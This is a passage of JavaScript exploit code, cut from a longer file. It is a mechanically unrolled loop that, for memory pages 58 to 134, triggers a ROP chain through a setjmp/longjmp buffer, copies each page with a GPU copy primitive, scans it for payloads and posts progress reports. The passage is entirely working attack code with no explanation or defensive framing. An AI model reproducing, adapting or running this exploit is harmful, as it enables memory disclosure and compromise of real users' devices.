      if (ss.pays > 0) p12fdPayPages.push(58);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(59), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[59] = ss;
      if (ss.pays > 0) p12fdPayPages.push(59);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(60), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[60] = ss;
      if (ss.pays > 0) p12fdPayPages.push(60);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(61), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[61] = ss;
      if (ss.pays > 0) p12fdPayPages.push(61);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(62), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[62] = ss;
      if (ss.pays > 0) p12fdPayPages.push(62);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(63), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[63] = ss;
      if (ss.pays > 0) p12fdPayPages.push(63);
      probePost('p12fd-scan-progress', 'p=63|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(64), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[64] = ss;
      if (ss.pays > 0) p12fdPayPages.push(64);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(65), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[65] = ss;
      if (ss.pays > 0) p12fdPayPages.push(65);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(66), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[66] = ss;
      if (ss.pays > 0) p12fdPayPages.push(66);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(67), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[67] = ss;
      if (ss.pays > 0) p12fdPayPages.push(67);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(68), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[68] = ss;
      if (ss.pays > 0) p12fdPayPages.push(68);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(69), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[69] = ss;
      if (ss.pays > 0) p12fdPayPages.push(69);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(70), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[70] = ss;
      if (ss.pays > 0) p12fdPayPages.push(70);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(71), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[71] = ss;
      if (ss.pays > 0) p12fdPayPages.push(71);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(72), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[72] = ss;
      if (ss.pays > 0) p12fdPayPages.push(72);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(73), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[73] = ss;
      if (ss.pays > 0) p12fdPayPages.push(73);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(74), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[74] = ss;
      if (ss.pays > 0) p12fdPayPages.push(74);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(75), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[75] = ss;
      if (ss.pays > 0) p12fdPayPages.push(75);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(76), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[76] = ss;
      if (ss.pays > 0) p12fdPayPages.push(76);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(77), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[77] = ss;
      if (ss.pays > 0) p12fdPayPages.push(77);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(78), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[78] = ss;
      if (ss.pays > 0) p12fdPayPages.push(78);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(79), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[79] = ss;
      if (ss.pays > 0) p12fdPayPages.push(79);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(80), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[80] = ss;
      if (ss.pays > 0) p12fdPayPages.push(80);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(81), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[81] = ss;
      if (ss.pays > 0) p12fdPayPages.push(81);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(82), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[82] = ss;
      if (ss.pays > 0) p12fdPayPages.push(82);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(83), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[83] = ss;
      if (ss.pays > 0) p12fdPayPages.push(83);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(84), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[84] = ss;
      if (ss.pays > 0) p12fdPayPages.push(84);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(85), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[85] = ss;
      if (ss.pays > 0) p12fdPayPages.push(85);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(86), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[86] = ss;
      if (ss.pays > 0) p12fdPayPages.push(86);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(87), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[87] = ss;
      if (ss.pays > 0) p12fdPayPages.push(87);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(88), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[88] = ss;
      if (ss.pays > 0) p12fdPayPages.push(88);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(89), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[89] = ss;
      if (ss.pays > 0) p12fdPayPages.push(89);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(90), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[90] = ss;
      if (ss.pays > 0) p12fdPayPages.push(90);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(91), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[91] = ss;
      if (ss.pays > 0) p12fdPayPages.push(91);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(92), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[92] = ss;
      if (ss.pays > 0) p12fdPayPages.push(92);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(93), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[93] = ss;
      if (ss.pays > 0) p12fdPayPages.push(93);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(94), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[94] = ss;
      if (ss.pays > 0) p12fdPayPages.push(94);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(95), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[95] = ss;
      if (ss.pays > 0) p12fdPayPages.push(95);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(96), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[96] = ss;
      if (ss.pays > 0) p12fdPayPages.push(96);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(97), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[97] = ss;
      if (ss.pays > 0) p12fdPayPages.push(97);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(98), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[98] = ss;
      if (ss.pays > 0) p12fdPayPages.push(98);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(99), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[99] = ss;
      if (ss.pays > 0) p12fdPayPages.push(99);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(100), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[100] = ss;
      if (ss.pays > 0) p12fdPayPages.push(100);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(101), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[101] = ss;
      if (ss.pays > 0) p12fdPayPages.push(101);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(102), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[102] = ss;
      if (ss.pays > 0) p12fdPayPages.push(102);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(103), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[103] = ss;
      if (ss.pays > 0) p12fdPayPages.push(103);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(104), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[104] = ss;
      if (ss.pays > 0) p12fdPayPages.push(104);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(105), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[105] = ss;
      if (ss.pays > 0) p12fdPayPages.push(105);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(106), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[106] = ss;
      if (ss.pays > 0) p12fdPayPages.push(106);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(107), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[107] = ss;
      if (ss.pays > 0) p12fdPayPages.push(107);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(108), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[108] = ss;
      if (ss.pays > 0) p12fdPayPages.push(108);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(109), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[109] = ss;
      if (ss.pays > 0) p12fdPayPages.push(109);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(110), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[110] = ss;
      if (ss.pays > 0) p12fdPayPages.push(110);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(111), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[111] = ss;
      if (ss.pays > 0) p12fdPayPages.push(111);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(112), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[112] = ss;
      if (ss.pays > 0) p12fdPayPages.push(112);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(113), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[113] = ss;
      if (ss.pays > 0) p12fdPayPages.push(113);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(114), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[114] = ss;
      if (ss.pays > 0) p12fdPayPages.push(114);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(115), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[115] = ss;
      if (ss.pays > 0) p12fdPayPages.push(115);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(116), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[116] = ss;
      if (ss.pays > 0) p12fdPayPages.push(116);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(117), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[117] = ss;
      if (ss.pays > 0) p12fdPayPages.push(117);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(118), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[118] = ss;
      if (ss.pays > 0) p12fdPayPages.push(118);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(119), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[119] = ss;
      if (ss.pays > 0) p12fdPayPages.push(119);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(120), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[120] = ss;
      if (ss.pays > 0) p12fdPayPages.push(120);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(121), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[121] = ss;
      if (ss.pays > 0) p12fdPayPages.push(121);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(122), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[122] = ss;
      if (ss.pays > 0) p12fdPayPages.push(122);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(123), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[123] = ss;
      if (ss.pays > 0) p12fdPayPages.push(123);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(124), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[124] = ss;
      if (ss.pays > 0) p12fdPayPages.push(124);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(125), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[125] = ss;
      if (ss.pays > 0) p12fdPayPages.push(125);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(126), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[126] = ss;
      if (ss.pays > 0) p12fdPayPages.push(126);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(127), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[127] = ss;
      if (ss.pays > 0) p12fdPayPages.push(127);
      probePost('p12fd-scan-progress', 'p=127|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(128), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[128] = ss;
      if (ss.pays > 0) p12fdPayPages.push(128);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(129), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[129] = ss;
      if (ss.pays > 0) p12fdPayPages.push(129);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(130), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[130] = ss;
      if (ss.pays > 0) p12fdPayPages.push(130);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(131), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[131] = ss;
      if (ss.pays > 0) p12fdPayPages.push(131);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(132), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[132] = ss;
      if (ss.pays > 0) p12fdPayPages.push(132);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(133), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[133] = ss;
      if (ss.pays > 0) p12fdPayPages.push(133);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(134), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[134] = ss;
      if (ss.pays > 0) p12fdPayPages.push(134);
    }
    if (p12fdPayPages.r) {
